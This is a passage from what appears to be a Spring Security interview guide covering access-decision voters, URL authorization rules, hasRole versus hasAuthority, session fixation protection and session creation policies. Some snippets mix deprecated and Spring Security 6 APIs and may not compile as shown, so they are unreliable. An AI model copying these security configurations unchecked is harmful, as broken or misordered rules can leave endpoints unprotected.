    boolean supports(ConfigAttribute attribute);
    boolean supports(Class<?> clazz);
}
```

**AccessDecisionVoter Interface:**
```java
public interface AccessDecisionVoter<S> {
    int ACCESS_GRANTED = 1;
    int ACCESS_DENIED = -1;
    int ACCESS_ABSTAIN = 0;
    
    int vote(
        Authentication authentication,
        S object,
        Collection<ConfigAttribute> attributes
    );
    
    boolean supports(ConfigAttribute attribute);
    boolean supports(Class<?> clazz);
}
```

**Three AccessDecisionManager Implementations:**

### 1. AffirmativeBased (Default)
**Strategy:** Grants access if ANY voter returns ACCESS_GRANTED

```java
// If at least one voter grants access → Access Granted
// If all voters abstain → Access Denied (if allowIfAllAbstainDecisions = false)

@Bean
public AccessDecisionManager accessDecisionManager() {
    List<AccessDecisionVoter<?>> voters = Arrays.asList(
        new RoleVoter(),
        new AuthenticatedVoter()
    );
    return new AffirmativeBased(voters);
}
```

**Use Case:** Most permissive - suitable for most applications

### 2. ConsensusBased
**Strategy:** Grants access if MORE voters grant than deny

```java
// GRANT votes > DENY votes → Access Granted
// DENY votes > GRANT votes → Access Denied
// Equal → Follows allowIfEqualGrantedDeniedDecisions setting

@Bean
public AccessDecisionManager consensusBasedManager() {
    List<AccessDecisionVoter<?>> voters = Arrays.asList(
        new RoleVoter(),
        new CustomVoter()
    );
    ConsensusBased manager = new ConsensusBased(voters);
    manager.setAllowIfEqualGrantedDeniedDecisions(false); // Deny on tie
    return manager;
}
```

**Use Case:** Democratic approach - requires majority agreement

### 3. UnanimousBased
**Strategy:** Grants access only if ALL voters grant (or abstain)

```java
// All voters must GRANT or ABSTAIN → Access Granted
// Any single DENY → Access Denied

@Bean
public AccessDecisionManager unanimousManager() {
    List<AccessDecisionVoter<?>> voters = Arrays.asList(
        new RoleVoter(),
        new TimeBasedVoter(),
        new IpAddressVoter()
    );
    return new UnanimousBased(voters);
}
```

**Use Case:** Most restrictive - high security requirements

**Common Voters:**

### RoleVoter
Checks if user has required role (starts with "ROLE_")

```java
public class RoleVoter implements AccessDecisionVoter<Object> {
    @Override
    public int vote(Authentication authentication, Object object,
                    Collection<ConfigAttribute> attributes) {
        
        int result = ACCESS_ABSTAIN;
        Collection<? extends GrantedAuthority> authorities = 
            authentication.getAuthorities();
        
        for (ConfigAttribute attribute : attributes) {
            if (attribute.getAttribute().startsWith("ROLE_")) {
                result = ACCESS_DENIED; // Found a role attribute
                
                for (GrantedAuthority authority : authorities) {
                    if (attribute.getAttribute().equals(authority.getAuthority())) {
                        return ACCESS_GRANTED;
                    }
                }
            }
        }
        
        return result;
    }
}
```

### AuthenticatedVoter
Handles IS_AUTHENTICATED_* attributes

```java
// Supports:
// IS_AUTHENTICATED_FULLY - fully authenticated (not remember-me)
// IS_AUTHENTICATED_REMEMBERED - authenticated or remember-me
// IS_AUTHENTICATED_ANONYMOUSLY - any user (including anonymous)

@Bean
public SecurityFilterChain filterChain(HttpSecurity http) {
    http.authorizeHttpRequests(auth -> auth
        .requestMatchers("/public/**").permitAll()
        .requestMatchers("/api/**").authenticated()
        .requestMatchers("/admin/**").fullyAuthenticated()
    );
}
```

### WebExpressionVoter
Evaluates SpEL expressions (most powerful)

```java
// Handles expressions like:
// hasRole('ADMIN')
// hasAuthority('READ')
// permitAll()
// hasIpAddress('192.168.1.0/24')
// etc.
```

**Custom Voter Example:**

```java
public class TimeBasedVoter implements AccessDecisionVoter<Object> {
    
    @Override
    public int vote(Authentication authentication, Object object,
                    Collection<ConfigAttribute> attributes) {
        
        for (ConfigAttribute attribute : attributes) {
            if ("TIME_RESTRICTED".equals(attribute.getAttribute())) {
                LocalTime now = LocalTime.now();
                LocalTime start = LocalTime.of(9, 0);  // 9 AM
                LocalTime end = LocalTime.of(17, 0);   // 5 PM
                
                if (now.isAfter(start) && now.isBefore(end)) {
                    return ACCESS_GRANTED;
                } else {
                    return ACCESS_DENIED;
                }
            }
        }
        
        return ACCESS_ABSTAIN;
    }
    
    @Override
    public boolean supports(ConfigAttribute attribute) {
        return "TIME_RESTRICTED".equals(attribute.getAttribute());
    }
    
    @Override
    public boolean supports(Class<?> clazz) {
        return true;
    }
}

// Usage
@Bean
public AccessDecisionManager accessDecisionManager() {
    List<AccessDecisionVoter<?>> voters = Arrays.asList(
        new RoleVoter(),
        new AuthenticatedVoter(),
        new TimeBasedVoter()  // Custom voter
    );
    return new AffirmativeBased(voters);
}
```

**Decision Flow:**

```mermaid
sequenceDiagram
    participant FSI as FilterSecurityInterceptor
    participant ADM as AccessDecisionManager
    participant V1 as RoleVoter
    participant V2 as AuthenticatedVoter
    participant V3 as CustomVoter
    
    FSI->>ADM: decide(auth, object, attributes)
    ADM->>V1: vote(auth, object, attributes)
    V1-->>ADM: ACCESS_GRANTED (1)
    ADM->>V2: vote(auth, object, attributes)
    V2-->>ADM: ACCESS_ABSTAIN (0)
    ADM->>V3: vote(auth, object, attributes)
    V3-->>ADM: ACCESS_DENIED (-1)
    
    ADM->>ADM: Apply Strategy
    
    alt AffirmativeBased
        ADM-->>FSI: Access Granted (at least one GRANTED)
    else ConsensusBased
        ADM-->>FSI: Access Denied (more DENIED than GRANTED)
    else UnanimousBased
        ADM-->>FSI: Access Denied (not all GRANTED)
    end
```

**Configuration Example:**

```java
@Configuration
@EnableWebSecurity
public class SecurityConfig {
    
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/public/**").permitAll()
                .requestMatchers("/admin/**").hasRole("ADMIN")
                .requestMatchers("/api/**").authenticated()
                .anyRequest().denyAll()
            )
            .accessDecisionManager(accessDecisionManager());
        
        return http.build();
    }
    
    @Bean
    public AccessDecisionManager accessDecisionManager() {
        List<AccessDecisionVoter<?>> voters = Arrays.asList(
            new RoleVoter(),
            new AuthenticatedVoter(),
            new WebExpressionVoter(),  // For SpEL support
            new TimeBasedVoter(),      // Custom
            new IpAddressVoter()       // Custom
        );
        
        // Use appropriate strategy
        AffirmativeBased manager = new AffirmativeBased(voters);
        manager.setAllowIfAllAbstainDecisions(false);
        return manager;
    }
}
```

---

### 15. How does URL-based authorization work with antMatchers/requestMatchers?

URL-based authorization configures which URLs require what permissions. Spring Security intercepts requests and checks authorization before allowing access.

```mermaid
graph TD
    A[HTTP Request] --> B{Filter Security Interceptor}
    B -->|Extract URL & Method| C[Request Matcher]
    
    C -->|Match Pattern| D{Which Rule Matches?}
    
    D -->|/public/**| E[permitAll<br/>No Auth Required]
    D -->|/api/**| F[authenticated<br/>Any Valid User]
    D -->|/admin/**| G[hasRole ADMIN<br/>Admin Only]
    D -->|/user/{id}/**| H[SpEL Expression<br/>#id == principal.id]
    
    E --> I[Grant Access]
    F --> J{Authenticated?}
    G --> K{Has ADMIN Role?}
    H --> L{Expression True?}
    
    J -->|Yes| I
    J -->|No| M[401 Unauthorized]
    
    K -->|Yes| I
    K -->|No| N[403 Forbidden]
    
    L -->|Yes| I
    L -->|No| N
    
    style E fill:#4caf50
    style I fill:#4caf50
    style M fill:#f44336
    style N fill:#f44336
```

**Request Matchers (Spring Security 6.x):**

```java
@Bean
public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
    http
        .authorizeHttpRequests(authorize -> authorize
            // Public endpoints - no authentication
            .requestMatchers("/", "/home", "/public/**").permitAll()
            
            // Specific HTTP methods
            .requestMatchers(HttpMethod.GET, "/api/products/**").permitAll()
            .requestMatchers(HttpMethod.POST, "/api/products/**").hasRole("ADMIN")
            
            // Role-based
            .requestMatchers("/admin/**").hasRole("ADMIN")
            .requestMatchers("/manager/**").hasAnyRole("ADMIN", "MANAGER")
            
            // Authority-based
            .requestMatchers("/api/delete/**").hasAuthority("DELETE_PRIVILEGE")
            
            // Multiple authorities
            .requestMatchers("/reports/**")
                .hasAnyAuthority("READ_REPORTS", "ADMIN")
            
            // Authenticated users
            .requestMatchers("/profile/**").authenticated()
            
            // Anonymous only (login page)
            .requestMatchers("/login", "/register").anonymous()
            
            // Fully authenticated (not remember-me)
            .requestMatchers("/settings/**").fullyAuthenticated()
            
            // SpEL expressions
            .requestMatchers("/user/{userId}/**")
                .access("@securityService.isOwner(authentication, #userId)")
            
            // IP address restriction
            .requestMatchers("/internal/**").hasIpAddress("192.168.1.0/24")
            
            // Deny all others
            .anyRequest().denyAll()
        );
    
    return http.build();
}
```

**AntMatchers (Deprecated in Spring Security 6.x):**

```java
// Old style with antMatchers (still works but deprecated)
http
    .authorizeRequests()
        .antMatchers("/public/**").permitAll()
        .antMatchers(HttpMethod.GET, "/api/**").authenticated()
        .antMatchers("/admin/**").hasRole("ADMIN")
        .anyRequest().authenticated();
```

**Pattern Matching Syntax:**

```java
// ? - matches one character
.requestMatchers("/api/user?").permitAll()
// Matches: /api/user1, /api/userA
// Not: /api/user12, /api/user

// * - matches zero or more characters in a path segment
.requestMatchers("/api/users/*").permitAll()
// Matches: /api/users/1, /api/users/john
// Not: /api/users/1/orders

// ** - matches zero or more path segments
.requestMatchers("/api/**").authenticated()
// Matches: /api/users, /api/users/1, /api/users/1/orders/2

// {variable} - path variable
.requestMatchers("/users/{userId}/**").authenticated()
// Matches: /users/123/profile, /users/456/orders

// Multiple patterns
.requestMatchers("/api/**", "/web/**").authenticated()
```

**Matching Order Matters:**

```java
@Bean
public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
    http
        .authorizeHttpRequests(auth -> auth
            // ❌ WRONG - specific patterns must come FIRST
            .anyRequest().authenticated()  // Catches everything!
            .requestMatchers("/public/**").permitAll()  // Never reached
            
            // ✅ CORRECT - most specific to least specific
            .requestMatchers("/public/**").permitAll()  // Most specific
            .requestMatchers("/api/admin/**").hasRole("ADMIN")
            .requestMatchers("/api/**").authenticated()
            .anyRequest().denyAll()  // Catch-all at end
        );
    
    return http.build();
}
```

**HTTP Method-Specific Rules:**

```java
http
    .authorizeHttpRequests(auth -> auth
        // Read-only public
        .requestMatchers(HttpMethod.GET, "/api/products/**").permitAll()
        
        // Write operations need authentication
        .requestMatchers(HttpMethod.POST, "/api/products/**")
            .hasAnyRole("ADMIN", "MANAGER")
        .requestMatchers(HttpMethod.PUT, "/api/products/**")
            .hasAnyRole("ADMIN", "MANAGER")
        .requestMatchers(HttpMethod.DELETE, "/api/products/**")
            .hasRole("ADMIN")
        
        // All other endpoints
        .anyRequest().authenticated()
    );
```

**RegEx Matchers:**

```java
http
    .authorizeHttpRequests(auth -> auth
        // Use regex for complex patterns
        .requestMatchers(RegexRequestMatcher.regexMatcher(
            "/api/users/[0-9]+")).authenticated()
        
        // Email-like pattern
        .requestMatchers(RegexRequestMatcher.regexMatcher(
            "/api/profile/[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}"))
            .authenticated()
    );
```

**MVC Matchers (Type-safe):**

```java
@Bean
public SecurityFilterChain filterChain(HttpSecurity http,
                                       HandlerMappingIntrospector introspector) {
    MvcRequestMatcher.Builder mvcMatcherBuilder = 
        new MvcRequestMatcher.Builder(introspector);
    
    http
        .authorizeHttpRequests(auth -> auth
            // Type-safe matching with MVC patterns
            .requestMatchers(mvcMatcherBuilder.pattern("/api/users/**"))
                .hasRole("USER")
            .requestMatchers(mvcMatcherBuilder.pattern("/admin/**"))
                .hasRole("ADMIN")
        );
    
    return http.build();
}
```

**Advanced SpEL Expressions:**

```java
http
    .authorizeHttpRequests(auth -> auth
        // Check if user owns the resource
        .requestMatchers("/api/orders/{orderId}/**")
            .access("@orderSecurity.isOwner(authentication, #orderId)")
        
        // Complex business logic
        .requestMatchers("/api/documents/{docId}")
            .access("""
                @documentSecurity.hasAccess(
                    authentication, 
                    #docId, 
                    'READ'
                )
            """)
        
        // Time-based access
        .requestMatchers("/reports/**")
            .access("@timeService.isDuringBusinessHours()")
        
        // IP + role combination
        .requestMatchers("/internal/**")
            .access("hasRole('ADMIN') and hasIpAddress('192.168.1.0/24')")
    );

// Custom security service
@Service("orderSecurity")
public class OrderSecurityService {
    public boolean isOwner(Authentication auth, Long orderId) {
        UserDetails user = (UserDetails) auth.getPrincipal();
        Order order = orderRepository.findById(orderId);
        return order.getUserId().equals(user.getId());
    }
}
```

**Multiple Security Filter Chains:**

```java
@Configuration
public class SecurityConfig {
    
    // API endpoints (JWT)
    @Bean
    @Order(1)
    public SecurityFilterChain apiFilterChain(HttpSecurity http) throws Exception {
        http
            .securityMatcher("/api/**")
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/api/public/**").permitAll()
                .anyRequest().authenticated()
            )
            .sessionManagement(session -> 
                session.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
            .csrf(csrf -> csrf.disable());
        
        return http.build();
    }
    
    // Web application (Form login)
    @Bean
    @Order(2)
    public SecurityFilterChain webFilterChain(HttpSecurity http) throws Exception {
        http
            .securityMatcher("/**")
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/", "/home").permitAll()
                .requestMatchers("/admin/**").hasRole("ADMIN")
                .anyRequest().authenticated()
            )
            .formLogin(Customizer.withDefaults())
            .csrf(Customizer.withDefaults());
        
        return http.build();
    }
}
```

**Common Patterns:**

```java
@Bean
public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
    http
        .authorizeHttpRequests(auth -> auth
            // Static resources
            .requestMatchers("/css/**", "/js/**", "/images/**").permitAll()
            
            // Health checks (for load balancers)
            .requestMatchers("/actuator/health").permitAll()
            
            // Swagger/OpenAPI documentation
            .requestMatchers(
                "/v3/api-docs/**",
                "/swagger-ui/**",
                "/swagger-ui.html"
            ).permitAll()
            
            // Public API endpoints
            .requestMatchers(HttpMethod.GET, "/api/v1/public/**").permitAll()
            
            // Authentication endpoints
            .requestMatchers("/api/auth/**").permitAll()
            
            // Admin panel
            .requestMatchers("/admin/**").hasRole("ADMIN")
            
            // API requires authentication
            .requestMatchers("/api/**").authenticated()
            
            // User profile (must be owner or admin)
            .requestMatchers("/users/{userId}/**")
                .access("@userSecurity.isOwnerOrAdmin(authentication, #userId)")
            
            // Everything else denied by default
            .anyRequest().denyAll()
        );
    
    return http.build();
}
```

**Best Practices:**

1. **Order Matters**: Most specific patterns first, general patterns last
2. **Explicit Deny**: Use `.anyRequest().denyAll()` instead of `.authenticated()`
3. **Static Resources**: Allow public access to CSS/JS/images
4. **Public Endpoints**: Clearly separate public from protected
5. **REST APIs**: Use HTTP method-specific rules
6. **Type Safety**: Use MvcRequestMatcher when possible
7. **Testing**: Test each endpoint's security configuration

---

### 16. What's the difference between hasRole() and hasAuthority()?

Both methods check user permissions, but they differ in how they handle the permission name.

```mermaid
graph LR
    A[User Authorities] --> B[ROLE_ADMIN]
    A --> C[ROLE_USER]
    A --> D[READ_PRIVILEGE]
    A --> E[WRITE_PRIVILEGE]
    
    B --> F[hasRole 'ADMIN']
    B --> G[hasAuthority 'ROLE_ADMIN']
    
    D --> H[hasAuthority 'READ_PRIVILEGE']
    
    F -.->|Spring adds<br/>ROLE_ prefix| G
    
    style F fill:#4caf50
    style G fill:#4caf50
    style H fill:#2196f3
```

**Key Differences:**

| Aspect | hasRole() | hasAuthority() |
|--------|-----------|----------------|
| **Prefix** | Automatically adds `ROLE_` | Uses exact string provided |
| **Input** | `hasRole('ADMIN')` | `hasAuthority('ROLE_ADMIN')` |
| **Stored As** | `ROLE_ADMIN` | `ROLE_ADMIN` or any string |
| **Convention** | For roles only | For any authority/permission |
| **Best For** | Coarse-grained (user types) | Fine-grained (specific permissions) |

**Storage in Database:**

```java
// Both stored with ROLE_ prefix in database
authorities: ["ROLE_ADMIN", "ROLE_USER", "READ_PRIVILEGE", "WRITE_PRIVILEGE"]
```

**Usage Examples:**

```java
// hasRole() - Spring adds "ROLE_" prefix automatically
@PreAuthorize("hasRole('ADMIN')")  // Checks for "ROLE_ADMIN"
public void adminMethod() { }

@PreAuthorize("hasRole('USER')")   // Checks for "ROLE_USER"
public void userMethod() { }

// hasAuthority() - Exact match, no prefix added
@PreAuthorize("hasAuthority('ROLE_ADMIN')")  // Must include "ROLE_"
public void adminMethod() { }

@PreAuthorize("hasAuthority('READ_PRIVILEGE')")  // No "ROLE_" prefix
public void readMethod() { }

@PreAuthorize("hasAuthority('WRITE_PRIVILEGE')")
public void writeMethod() { }
```

**In Configuration:**

```java
@Bean
public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
    http
        .authorizeHttpRequests(auth -> auth
            // hasRole() - automatic ROLE_ prefix
            .requestMatchers("/admin/**").hasRole("ADMIN")
            // Equivalent to: hasAuthority("ROLE_ADMIN")
            
            .requestMatchers("/manager/**").hasAnyRole("ADMIN", "MANAGER")
            // Equivalent to: hasAnyAuthority("ROLE_ADMIN", "ROLE_MANAGER")
            
            // hasAuthority() - exact match
            .requestMatchers("/api/read/**").hasAuthority("READ_PRIVILEGE")
            
            .requestMatchers("/api/write/**")
                .hasAnyAuthority("WRITE_PRIVILEGE", "ROLE_ADMIN")
            
            .anyRequest().authenticated()
        );
    
    return http.build();
}
```

**Common Mistake:**

```java
// ❌ WRONG - Double prefix
@PreAuthorize("hasRole('ROLE_ADMIN')")  // Looks for "ROLE_ROLE_ADMIN"

// ✅ CORRECT
@PreAuthorize("hasRole('ADMIN')")       // Looks for "ROLE_ADMIN"
// OR
@PreAuthorize("hasAuthority('ROLE_ADMIN')")  // Looks for "ROLE_ADMIN"
```

**Combining Roles and Authorities:**

```java
// Entity model
@Entity
public class User {
    @ManyToMany
    private Set<Role> roles;  // ADMIN, MANAGER, USER
    
    @ManyToMany
    private Set<Permission> permissions;  // READ, WRITE, DELETE
}

// Service
public Collection<? extends GrantedAuthority> getAuthorities(User user) {
    Set<GrantedAuthority> authorities = new HashSet<>();
    
    // Add roles with ROLE_ prefix
    user.getRoles().forEach(role -> 
        authorities.add(new SimpleGrantedAuthority("ROLE_" + role.getName()))
    );
    
    // Add permissions without prefix
    user.getPermissions().forEach(permission ->
        authorities.add(new SimpleGrantedAuthority(permission.getName()))
    );
    
    return authorities;
}

// Usage
@PreAuthorize("hasRole('ADMIN') or hasAuthority('DELETE_USER')")
public void deleteUser(Long userId) { }
```

**Practical Recommendation:**

```java
// For user categories/types → Use hasRole()
@PreAuthorize("hasRole('ADMIN')")
@PreAuthorize("hasRole('CUSTOMER')")
@PreAuthorize("hasRole('VENDOR')")

// For specific permissions → Use hasAuthority()
@PreAuthorize("hasAuthority('USER_DELETE')")
@PreAuthorize("hasAuthority('ORDER_PROCESS')")
@PreAuthorize("hasAuthority('REPORT_GENERATE')")

// Combined approach
@PreAuthorize("hasRole('MANAGER') and hasAuthority('APPROVE_EXPENSE')")
public void approveExpense(Expense expense) { }
```

---

## Session Management

### 17. How does Spring Security manage sessions? What is session fixation and how does Spring Security prevent it?

```mermaid
sequenceDiagram
    participant User
    participant Browser
    participant Server
    participant Session as Session Store
    
    Note over User,Session: Session Fixation Attack (Without Protection)
    User->>Browser: Visit malicious site
    Browser->>Server: Request with attacker's JSESSIONID=123
    Server->>Session: Create session 123
    Server-->>Browser: Set cookie JSESSIONID=123
    User->>Browser: Login with credentials
    Browser->>Server: Login (JSESSIONID=123)
    Server->>Server: Authenticate user
    Server->>Session: Associate user with session 123
    Note right of Server: ❌ Attacker can use JSESSIONID=123!
    
    Note over User,Session: With Session Fixation Protection
    User->>Browser: Visit malicious site
    Browser->>Server: Request with attacker's JSESSIONID=123
    Server->>Session: Create session 123
    User->>Browser: Login with credentials
    Browser->>Server: Login (JSESSIONID=123)
    Server->>Server: Authenticate user
    Server->>Session: Invalidate session 123
    Server->>Session: Create NEW session 456
    Server-->>Browser: Set cookie JSESSIONID=456
    Note right of Server: ✅ Old session ID useless!
```

**Session Management Configuration:**

```java
@Bean
public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
    http
        .sessionManagement(session -> session
            // Session fixation protection (default: changeSessionId)
            .sessionFixation()
                .changeSessionId()  // Migrate to new session ID (Servlet 3.1+)
                // .migrateSession()  // Create new session, copy attributes
                // .newSession()      // Create new session, don't copy attributes
                // .none()            // Don't protect (not recommended)
            
            // Session creation policy
            .sessionCreationPolicy(SessionCreationPolicy.IF_REQUIRED)
            
            // Concurrent session control
            .maximumSessions(1)
                .maxSessionsPreventsLogin(true)  // Prevent new login
                .expiredUrl("/login?expired")
            
            // Invalid session handling
            .invalidSessionUrl("/login?invalid")
            
            // Session timeout (in web.xml or application.properties)
            // server.servlet.session.timeout=30m
        );
    
    return http.build();
}
```

**Session Fixation Protection Strategies:**

1. **changeSessionId()** (Default, Recommended)
   - Changes session ID but keeps session attributes
   - Uses container's session ID change mechanism
   - Most efficient (Servlet 3.1+)

2. **migrateSession()**
   - Creates new session and copies all attributes
   - Invalidates old session
   - Works with older servlet containers

3. **newSession()**
   - Creates completely new session
   - Doesn't copy attributes
   - More secure but loses session data

4. **none()**
   - No protection (dangerous!)
   - Only use if you handle it manually

**Session Fixation Attack Example:**

```
1. Attacker gets a session ID from your site
   GET /app → JSESSIONID=ABC123

2. Attacker tricks victim to use this session ID
   Send link: http://yoursite.com/login?JSESSIONID=ABC123

3. Victim logs in with that session ID
   POST /login (username=victim, password=secret)
   Uses JSESSIONID=ABC123

4. Without protection: Attacker can use ABC123 to access victim's account!

5. With protection: Session ID changes to DEF456 after login
   Attacker's ABC123 is now invalid
```

**Session Creation Policies:**

```java
public enum SessionCreationPolicy {
    // Always create a session
    ALWAYS,
    
    // Create session if required (default)
    IF_REQUIRED,
    
    // Never create session, but use existing ones
    NEVER,
    
    // Never create or use sessions (stateless)
    STATELESS  // For REST APIs with JWT
}
```

**Configuration Examples:**

```java
// Web application with session
@Bean
public SecurityFilterChain webSecurityChain(HttpSecurity http) throws Exception {
    http
        .sessionManagement(session -> session
            .sessionCreationPolicy(SessionCreationPolicy.IF_REQUIRED)
            .sessionFixation().changeSessionId()
            .maximumSessions(1)
                .maxSessionsPreventsLogin(false)  // Kick out old session
        );
    
    return http.build();
}

// REST API (stateless)
@Bean
public SecurityFilterChain apiSecurityChain(HttpSecurity http) throws Exception {
    http
        .securityMatcher("/api/**")
        .sessionManagement(session -> session
            .sessionCreationPolicy(SessionCreationPolicy.STATELESS)
            // No sessions used - JWT tokens instead
        )
        .csrf(csrf -> csrf.disable());  // CSRF not needed for stateless
    
    return http.build();
}
```

**Concurrent Session Control:**

```java
http
    .sessionManagement(session -> session
        // Allow only 1 concurrent session per user
        .maximumSessions(1)
            
            // Option 1: Prevent new login (keep old session)
            .maxSessionsPreventsLogin(true)
            
            // Option 2: Expire old session (allow new login)
            .maxSessionsPreventsLogin(false)
            
            // Where to redirect when session expires
            .expiredUrl("/login?expired")
            
            // Custom expired session strategy
            .expiredSessionStrategy(new CustomExpiredSessionStrategy())
    );

// Required bean for concurrent session control
@Bean
public HttpSessionEventPublisher httpSessionEventPublisher() {
    return new HttpSessionEventPublisher();
}
```

**Session Registry (Track Active Sessions):**

```java
@Configuration
public class SecurityConfig {
    
    @Bean
    public SessionRegistry sessionRegistry() {
        return new SessionRegistryImpl();
    }
    
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http, 
                                           SessionRegistry sessionRegistry) {
        http
            .sessionManagement(session -> session
                .maximumSessions(2)
                .sessionRegistry(sessionRegistry)
            );
        
        return http.build();
    }
}

// Get all active sessions
@Service
public class SessionService {
    @Autowired
    private SessionRegistry sessionRegistry;
    
    public List<String> getAllActiveSessions() {
        return sessionRegistry.getAllPrincipals().stream()
            .flatMap(principal -> 
                sessionRegistry.getAllSessions(principal, false).stream())
            .map(SessionInformation::getSessionId)
            .collect(Collectors.toList());
    }
    
    public void expireUserSessions(String username) {
        sessionRegistry.getAllPrincipals().stream()
            .filter(principal -> principal.toString().equals(username))
            .flatMap(principal -> 
                sessionRegistry.getAllSessions(principal, false).stream())
            .forEach(SessionInformation::expireNow);
    }
}
```

**Session Timeout Configuration:**

```properties
# application.properties

# Session timeout (30 minutes)
server.servlet.session.timeout=30m

# Session cookie settings
server.servlet.session.cookie.name=JSESSIONID
server.servlet.session.cookie.http-only=true
server.servlet.session.cookie.secure=true  # HTTPS only
server.servlet.session.cookie.same-site=strict
server.servlet.session.cookie.max-age=1800  # 30 minutes
```

**Custom Session Management:**

```java
@Component
public class CustomSessionManagement {
    
    // Store additional session data
    public void saveSessionData(HttpSession session, String key, Object value) {
        session.setAttribute(key, value);
    }
    
    // Retrieve session data
    public Object getSessionData(HttpSession session, String key) {
        return session.getAttribute(key);
    }
    
    // Invalidate session on logout
    public void logout(HttpServletRequest request) {
        HttpSession session = request.getSession(false);
        if (session != null) {
            session.invalidate();
        }
        SecurityContextHolder.clearContext();
    }
}
```

**Best Practices:**

1. **Always use session fixation protection** (changeSessionId or migrateSession)
2. **Use STATELESS for REST APIs** with JWT tokens
3. **Set appropriate session timeouts** (not too long)
4. **Use HTTPS** to protect session cookies
5. **Enable HttpOnly and Secure flags** on cookies
6. **Implement concurrent session control** if needed
7. **Monitor and log session activity**
8. **Clear SecurityContext** on logout

---

### 18. What are the different session creation policies?

Session creation policies determine how Spring Security interacts with HTTP sessions.

```mermaid
graph TD
    A[SessionCreationPolicy] --> B[ALWAYS]
    A --> C[IF_REQUIRED]
    A --> D[NEVER]
    A --> E[STATELESS]
    
    B --> F[Always creates session<br/>Even if not needed]
    C --> G[Creates if needed<br/>Default behavior]
    D --> H[Never creates<br/>Uses existing]
    E --> I[No sessions at all<br/>Pure stateless]
    
    F --> J[Use Case:<br/>Complex session tracking]
    G --> K[Use Case:<br/>Normal web apps]
    H --> L[Use Case:<br/>External session management]
    I --> M[Use Case:<br/>REST APIs with JWT]
    
    style B fill:#e1bee7
    style C fill:#c5e1a5
    style D fill:#fff59d
    style E fill:#81d4fa
```

### 1. ALWAYS

**Behavior:**
- Spring Security will ALWAYS create an HttpSession
- Creates session immediately, even before authentication
- Session exists throughout the request lifecycle

**Configuration:**
```java
http
    .sessionManagement(session -> session
        .sessionCreationPolicy(SessionCreationPolicy.ALWAYS)
    );
```

**Use Cases:**
- Need session for tracking before authentication
- Complex session-based workflows
- Pre-authentication data storage

**Characteristics:**
- ✅ Session always available
- ❌ More memory usage
- ❌ Unnecessary sessions for stateless endpoints

---

### 2. IF_REQUIRED (Default)

**Behavior:**
- Creates session only when needed
- Most common and practical approach
- Spring Security creates session for things like:
  - Storing SecurityContext
  - CSRF tokens
  - Remember-me functionality

**Configuration:**
```java
http
    .sessionManagement(session -> session
        .sessionCreationPolicy(SessionCreationPolicy.IF_REQUIRED)
    );
```

**Use Cases:**
- Standard web applications
- Form-based authentication
- Mixed stateful/stateless endpoints

**Characteristics:**
- ✅ Efficient resource usage
- ✅ Flexible
- ✅ Default choice for most apps

**Example Scenario:**
```java
// Session NOT created
GET /public/info  → No authentication needed → No session

// Session IS created
POST /login → Authentication needed → Session created
GET /profile → SecurityContext needs storage → Session used
```

---

### 3. NEVER

**Behavior:**
- Spring Security will NEVER create a session
- Will USE existing session if one already exists
- Useful when session is managed externally

**Configuration:**
```java
http
    .sessionManagement(session -> session
        .sessionCreationPolicy(SessionCreationPolicy.NEVER)
    );
```

**Use Cases:**
- External session management (e.g., portal environment)
- Application server handles sessions
- Servlet container creates sessions

**Characteristics:**
- ✅ Uses existing sessions
- ❌ Doesn't create new ones
- ❌ SecurityContext may not persist between requests

**Important:** You're responsible for session creation elsewhere!

```java
// In your servlet/controller
HttpSession session = request.getSession(true);  // You create it
// Spring Security will use it but won't create it
```

---

### 4. STATELESS

**Behavior:**
- Completely stateless - NO sessions at all
- Spring Security won't create OR use sessions
- SecurityContext not stored between requests
- Every request must contain full authentication information

**Configuration:**
```java
http
    .sessionManagement(session -> session
        .sessionCreationPolicy(SessionCreationPolicy.STATELESS)
    )
    .csrf(csrf -> csrf.disable());  // Usually disable CSRF for stateless
```

**Use Cases:**
- REST APIs with JWT/OAuth tokens
- Microservices
- Stateless authentication
- High scalability requirements

**Characteristics:**
- ✅ Perfect for REST APIs
- ✅ Horizontal scalability
- ✅ No session storage overhead
- ❌ No CSRF protection (not needed)
- ❌ Must send credentials/token with every request

**Complete Stateless API Example:**

```java
@Configuration
@EnableWebSecurity
public class StatelessSecurityConfig {
    
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http, 
                                           JwtAuthenticationFilter jwtFilter) {
        http
            .securityMatcher("/api/**")
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/api/auth/**").permitAll()
                .anyRequest().authenticated()
            )
            .sessionManagement(session -> session
                .sessionCreationPolicy(SessionCreationPolicy.STATELESS)
            )
            .csrf(csrf -> csrf.disable())
            .addFilterBefore(jwtFilter, 
                UsernamePasswordAuthenticationFilter.class);
        
        return http.build();
    }
}

// JWT Filter for stateless authentication
@Component
public class JwtAuthenticationFilter extends OncePerRequestFilter {
    
    @Override
    protected void doFilterInternal(HttpServletRequest request,
                                    HttpServletResponse response,
                                    FilterChain filterChain) {
        
        String token = extractToken(request);
        
        if (token != null && jwtService.validateToken(token)) {
            // Extract user from token
            String username = jwtService.getUsernameFromToken(token);
            
            // Create authentication for THIS REQUEST ONLY
            Authentication auth = new UsernamePasswordAuthenticationToken(
                username, null, getAuthorities(token));
            
            // Set in SecurityContext (NOT stored in session)
            SecurityContextHolder.getContext().setAuthentication(auth);
        }
        
        filterChain.doFilter(request, response);
    }
}
```

---

**Comparison Table:**

| Policy | Creates Session? | Uses Existing? | Use Case | Scalability |
|--------|-----------------|----------------|----------|-------------|
| **ALWAYS** | ✅ Always | ✅ Yes | Complex tracking | ⭐ Low |
| **IF_REQUIRED** | ✅ When needed | ✅ Yes | Web apps | ⭐⭐ Medium |
| **NEVER** | ❌ Never | ✅ Yes | External sessions | ⭐⭐ Medium |
| **STATELESS** | ❌ Never | ❌ No | REST APIs | ⭐⭐⭐ High |

---

**Choosing the Right Policy:**

```java
// Web Application with Login
@Bean
